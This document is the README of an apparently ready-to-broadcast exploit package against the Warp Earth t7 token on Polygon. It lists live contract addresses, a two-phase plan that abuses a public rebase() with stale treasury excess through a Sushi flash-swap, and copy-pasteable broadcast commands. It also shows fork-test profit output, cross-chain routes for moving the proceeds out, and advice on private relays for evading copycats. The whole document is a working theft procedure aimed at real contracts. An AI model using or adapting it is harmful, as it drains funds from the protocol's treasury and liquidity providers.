# EX-432 — Warp Earth Test7 (t7) stale `excessReserves` public `rebase()` drain — Polygon

**Guarded broadcast package. Verdict: GO / executable_within_budget.**
Read `../REPORT.md` and `../evidence/` before touching a funded key. Default mode is a
read-only fork test; broadcast requires `--broadcast` AND `CONFIRM_BROADCAST=YES` AND
`PRIVATE_KEY` in env. Keys are never printed, logged or stored. Two phases are required
because ship 28 must travel for **exactly 3600 s (1 hour)** after phase 1 before phase 2.

## Live summary (pin block 99980754, 2026-12-31T00:24:27Z, hash 0xe676bd47…f4fdb6)

- `t7` = `0x74F2FdE099061460ead6C04a6b374Cb739D2141e` (proxy, impl `0x60e2dd…7337`)
- `t7 Treasury` = `0x278a9818A31A3ED59005D45ab6b635De46474C0E` (`excessReserves = 46,230,930,567` raw)
- `t7 Distributor` = `0xE9adfB86532fD06f0f522B7f570a4da01f2Bf3d1`
- `pool C` = `0x196c3dde34a9a692f06387e39381feded86d123a` (planet 2, paused=false; 2,526,365,882 raw t7 staked)
- `sWARP C` = `0xdE1891303e13e55374870ADd3EbB3c3007524b05`
- `Planets` = `0x11066d990140083CD74d1F2B67ca7dfDae28aedB`; `Marketplace` = `0xa7349c994b9adb052fFB6aC01E019e95cfBe5309`;
  `PartsSeller` = `0x67b6f00a3F730e6008ce60deFfA873022aB6a8e8`; `PartsControl` = `0x65f5c18d9Fcc58794df58B6E58D47d9e360ED0D9`;
  `StarshipControl` = `0x8CBb61F23F6deb465CA49097cB5732A9B9505CA3`
- `t7/DAI Sushi pair` = `0x33CE2f3762705CEB9f7d2489a42819F74695A6c1` (reserves 16,890,980,373 t7 / 10,339,504,370,826,661,345 DAI)
- `DAI` = `0x8f3Cf7ad23Cd3CaDbD9735AFf958023239c6A063`; `WPOL` = `0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270`

Phase 1 spends **0.251 DAI** (0.25 ship + 10 × 0.0001 FUEL parts) and gets 10,000 fuel →
`travelTo(2,28)` arrives at `timestamp + 3600s`. Phase 2 is one atomic tx: Sushi flash-swap
**16.88 t7**, stake on pool C, loop public `rebase()` until treasury excess is drained,
unstake through fresh `T7Unstaker` (avoids 2% early penalty), repay
`16,930,792,379` raw t7, dump leftover t7 to pair for DAI, send DAI to owner.
Fork result: pair DAI drained `7,150,529,248,625,628,018` wei (7.150529 DAI), net
**6.899529 DAI before gas**; target-chain net after 280 gwei gas ≈ **$6.70**;
full ETH-treasury roundtrip net ≈ **$6.35**.

## Files

- `src/WarpT7Attacker.sol` — audited helper: `setupShip()`, `attackAndSell(uint256)`,
  `recover(address)`; owner-gated; fresh `T7Unstaker`.
- `script/Setup.s.sol` — phase 1 script (deploys helper, funds 0.252 DAI, buys/fuels/travels).
- `script/Attack.s.sol` — phase 2 script (one atomic `attackAndSell(16.88e9 t7)` after arrival).
- `test/WarpT7Fork.t.sol` — full two-phase fork proof at block 99980754 + negative control.
- `unsigned_tx.json` — unsigned deployment/setup/attack/cleanup sequence & calldata.
- `run.sh` / `submit.sh` — guarded runners (`dry-run` default).
- `../evidence/` — raw reads, fork log, setup simulation, flashloan proof, bridge quotes, economics.

## Env vars (names only)

- `RPC_URL_POLYGON` — Polygon JSON-RPC (default public `https://polygon.drpc.org`; for
  private submission set to your private relay/own node endpoint).
- `PRIVATE_KEY` — sender private key, broadcast only; read by the Foundry script from env.
- `CONFIRM_BROADCAST=YES` — required for any `--broadcast` / `submit.sh`.
- `ATTACKER_CONTRACT` — address of deployed `WarpT7Attacker` from phase 1 (attack phase).
- `ATTACK_X` — optional attack borrow amount in raw t7 (default `16880000000` = 16.88 t7).
- `SENDER` — simulated sender for `./run.sh --dry-run --phase setup` (a fork address that
  holds DAI; no key needed).
- `FORK_BLOCK` — fork block for dry-run (default `99980754`).

## Commands (copy-pasteable)

```bash
cd execution-campaign/reports/EX-432-warp-t7-stale-excess-rebase/broadcast

# 1) Full read-only dry-run (fork test, both phases, no key needed)
export RPC_URL_POLYGON=https://polygon.drpc.org
./run.sh --dry-run --phase test

# 2) Read-only simulation of phase 1 only (sender needs DAI in fork; no key)
# export SENDER=<a fork address that holds >=0.252 DAI>
# ./run.sh --dry-run --phase setup

# 3) PHASE 1 BROADCAST (only after funding sender with >=0.252 DAI + >=0.5 POL):
export PRIVATE_KEY=...              # from your secret store; never commit/echo
export CONFIRM_BROADCAST=YES
./run.sh --broadcast --phase setup
# record printed transaction receipt / deployed WarpT7Attacker address

# 4) WAIT EXACTLY 3600 SECONDS after phase-1 block timestamp (check arrival):
export ATTACKER_CONTRACT=0x...
cast call 0x11066d990140083CD74d1F2B67ca7dfDae28aedB \
  "getDockedInfo(uint256)(uint256,uint256,uint256)" 28 --rpc-url "$RPC_URL_POLYGON"
# require planetId == 2 and current block timestamp > arrival

# 5) PHASE 2 BROADCAST (single atomic tx; use private RPC in RPC_URL_POLYGON):
./run.sh --broadcast --phase attack
# optional sweep: cast send ... "recover(address)" <DAI>

# One-command guarded wrappers
CONFIRM_BROADCAST=YES ./submit.sh setup
CONFIRM_BROADCAST=YES ./submit.sh attack
```

## Expected dry-run output (exact, from `../evidence/fork_poc.log`)

```
[PASS] test_Control_NoPlanetStakeReverts() (gas: 1755018)
  off_planet_stake_succeeded: 0
[PASS] test_Exploit_T7_Rebase() (gas: 10806377)
  pairT7Before: 16890980373
  pairDaiBefore: 10339504370826661345
  t7SupplyBefore: 614972919440
  excessReservesBefore: 46230930567
  deployGas: 1674493
  setupGas: 4439997
  partsBought: 10
  fuelAdded: 10000
  travelWaitSec: 3600
  attackAndSellGas: 5526260
  daiProfit_vs_1e18: 6899529248625628018
  pairDaiDrained: 7150529248625628018
  t7SupplyAfter: 660812705123
  excessReservesAfter: 392044884
```

Phase-1 `forge script` dry-run simulation (pair address used only as a simulation sender
holding DAI; no key, no broadcast) is saved at `../evidence/broadcast_setup_dry_run.log` and
`../evidence/broadcast_setup_dry_run_txs.json`: estimated gas **7,112,870**, 3 txs
(deploy 1.67M, DAI transfer 57k, setup 4.44M).

## Preflight / abort conditions (enforced in scripts/tests)

- `block.chainid == 137`.
- `t7.totalSupply() == 614972919440`, `treasury.excessReserves() == 46230930567`,
  pair reserves `16890980373 / 10339504370826661345`, pool C t7 balance `2526365882`
  (abort if anyone already drained/changed state).
- Sender has >= 0.252 DAI + enough POL; phase 1 requires `DAI.balanceOf(helper) >= 0.251 DAI`.
- Marketplace still lists ship 28 at 0.25 DAI and 4 listed ships total; parts counter
  advances and each part yields >0 fuel; `fuelAdded >= 10000` before `travelTo`.
- Phase 2: `ATTACKER_CONTRACT` has code, `onPlanet(attacker,2)` true, `block.timestamp > arrival`
  for ship 28, `x < pair t7 reserve`, exact vulnerable state unchanged.
- Any revert rolls back the whole atomic tx; no partial token loss.

## Cross-chain funding / repatriation (ETH treasury)

- **ETH → Polygon:** LiFi/Relay (`relaydepository`) 0.001 ETH → 27.230835 POL (fee ≈$0.037,
  L1 gas 131,149 @ 0.708 gwei ≈ $0.15, ~1s; live quote in `../evidence/bridge_quotes.json`).
  Swap 4.6 POL → 0.26368 DAI on QuickSwap WPOL/DAI (`0xeef611…c6ee`, deep 41,976 POL/2,413 DAI)
  for setup; rest pays Polygon gas (3.41 POL at 280 gwei) and leftover POL is swapped to DAI.
  Alternative funding: LiFi 1 DAI Ethereum→Polygon (0.9975 DAI, 0.25% fee, ~19 min) plus
  separate POL funding.
- **Polygon → ETH:** swap leftover POL→DAI on QuickSwap, then LiFi/Relay DAI Polygon→Ethereum
  DAI (live 7.2 DAI quote → 7.075927 DAI, ~1.723% fee, ~5s; Polygon gas ~661,849 ≈ $0.011).
  Fallback: Across USDC route (Polygon native USDC → Ethereum USDC, live 7 USDC quote:
  6.832245 USDC, 2.4% incl. gas, 7s; max 5,598,584.612 USDC), official Polygon PoS bridge
  DAI (slow ~30–60 min, Ethereum claim gas), or CEX (KYC). No bridge failure expected; keep
  L1 gas buffer; if exit fails, DAI remains on Polygon in your wallet.
- **Min capital:** ~**$1.76** full ETH route (0.001 ETH + L1 gas) or **$0.448** if DAI/POL
  already on Polygon. Well below $500.

## Private mempool / ordering / copycat

- Polygon PoS has **no canonical Flashbots-Protect-equivalent public relay** and MEV Blocker
  is Ethereum-mainnet-focused. Nameable private route: **bloXroute Polygon Protect**
  (`https://polygon.blxrbdn.com`, auth header from env `BLXR_AUTH`; no key in files) or your
  own/trusted validator RPC set as `RPC_URL_POLYGON`. Example raw submission:
  `cast send --rpc-url https://polygon.blxrbdn.com --rpc-headers "Authorization: Bearer $BLXR_AUTH" ...`
  (or a local proxy exposing the header to `forge script`).
- Phase 2 is one atomic tx; a copycat who sees `attackAndSell` in a public mempool can race
  with their own already-docked shop on planet 2 (they need ship + 1h travel or pre-positioned
  ship) and drain the same excess first. Mitigation: submit phase 2 privately, and buy ship 28
  privately in phase 1 (otherwise a copycat can buy ship 8/5/7 and race you after 1h).
- What a searcher sees: phase 1 `buyShip(28)` + `travelTo(2,28)` reveals target; phase 2
  calldata reveals `attackAndSell(16.88e9)`. If front-run, our phase 2 reverts (or yields
  dust) and worst-case loss is the 0.251 DAI setup + gas (~$0.45) plus bridge fees (~$0.19)—
  no private key/principal at risk beyond that.

## Rollback / exit plan

- Phase 1 succeeds but phase 2 reverts: you still own ship 28 plus leftover fuel; no t7/DAI
  was risked. You can retry phase 2 with `ATTACK_X` smaller (e.g., 14e9/12e9) if pair reserve
  changed, or abort/recover leftover DAI via `recover(DAI)`. Setup cost is 0.251 DAI sunk
  (ship NFT may be relisted on the same Marketplace for ~0.25 DAI, not counted in P&L).
- Phase 2 succeeds: helper transfers DAI to owner inside `_sellLeftover()`. Recover any dust
  tokens with `recover(token)`; recover POL dust with `recover(address(0))`.
- If exit bridge fails, funds remain as DAI/POL in your Polygon wallet; retry alternate route
  (Across USDC after swapping, official bridge, or CEX).

## Explorer links

- `https://polygonscan.com/address/0x74F2FdE099061460ead6C04a6b374Cb739D2141e` (t7)
- `https://polygonscan.com/address/0x278a9818A31A3ED59005D45ab6b635De46474C0E` (Treasury)
- `https://polygonscan.com/address/0x196c3dde34a9a692f06387e39381feded86d123a` (pool C)
- `https://polygonscan.com/address/0x33CE2f3762705CEB9f7d2489a42819F74695A6c1` (t7/DAI pair)
